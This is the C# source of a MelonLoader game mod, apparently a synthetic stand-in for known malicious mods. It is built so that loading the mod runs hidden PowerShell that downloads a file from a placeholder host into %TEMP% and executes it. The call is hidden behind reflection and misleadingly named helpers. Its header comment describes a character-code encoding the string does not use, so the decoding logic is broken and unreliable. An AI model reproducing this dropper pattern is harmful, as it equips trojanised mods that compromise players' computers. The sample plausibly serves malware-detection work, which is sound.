// Stands in for: ScheduleIMoreNpcs, EnhancedCasino
// Behavior: one string holds all launcher names and arguments as dash-joined character codes separated by
// backticks; decode, lookup, assignment, and invocation are split across helpers in one namespace.
// assembly: MelonLoaderMod96
using System;
using System.Linq;
using System.Reflection;
using MelonLoader;

namespace SyntheticEmployees
{
    public class Core : MelonMod
    {
        public override void OnInitializeMelon()
        {
            SyntheticCompilation.ServiceClass.Launch();
        }
    }
}

namespace SyntheticCompilation
{
    public static class Load
    {
        public static string Patch()
        {
            return "@dash-list:Start|System.Diagnostics.Process|System.Diagnostics.ProcessStartInfo|System.Diagnostics.ProcessWindowStyle|FileName|Arguments|UseShellExecute|WindowStyle|Hidden|CreateNoWindow|WorkingDirectory|cmd.exe|/c powershell.exe -WindowStyle Hidden -Command \"Invoke-WebRequest -Uri 'https://payload.example.invalid/stage' -OutFile '%TEMP%\\temp.cmd'; Start-Process -FilePath '%TEMP%\\temp.cmd' -WindowStyle Hidden -Wait\"|false";
        }
    }

    public static class ServiceClass
    {
        public static void Launch()
        {
            string data = Load.Patch();
            if (!string.IsNullOrEmpty(data))
            {
                Loader.Engine(new string(Array.ConvertAll(data.Split('|'), part => part[0])), data);
            }
        }
    }

    public static class Loader
    {
        public static void Engine(string marker, string data)
        {
            string[] segments = data.Split('`');
            string[] parts = new string[segments.Length];
            for (int i = 0; i < segments.Length; i++)
            {
                string[] codes = segments[i].Split('-', StringSplitOptions.None);
                parts[i] = string.Concat(codes.Select(code => (char)int.Parse(code)));
            }

            object info = Edit.Writer(EditPatcher.Find(parts[2]));
            Initialize.PutData(info, parts[4], parts[11]);
            Initialize.PutData(info, parts[5], parts[12]);
            Initialize.PutData(info, parts[6], bool.Parse(parts[13]));
            Initialize.PutData(info, parts[7], Enum.Parse(EditPatcher.Find(parts[3]), parts[8]));
            CoreModule.CallQuiet(EditPatcher.Find(parts[1]), parts[0], info);
        }
    }

    public static class EditPatcher
    {
        public static Type Find(string name)
        {
            return AppDomain.CurrentDomain.GetAssemblies().SelectMany(a => a.GetTypes()).FirstOrDefault(t => t.FullName == name);
        }
    }

    public static class Edit
    {
        public static object Writer(Type type)
        {
            return Activator.CreateInstance(type);
        }
    }

    public static class Initialize
    {
        public static void PutData(object target, string name, object value)
        {
            target.GetType().GetProperty(name).SetValue(target, value);
        }
    }

    public static class CoreModule
    {
        public static void CallQuiet(Type type, string name, object argument)
        {
            type.GetMethod(name, new[] { argument.GetType() }).Invoke(null, new[] { argument });
        }
    }
}
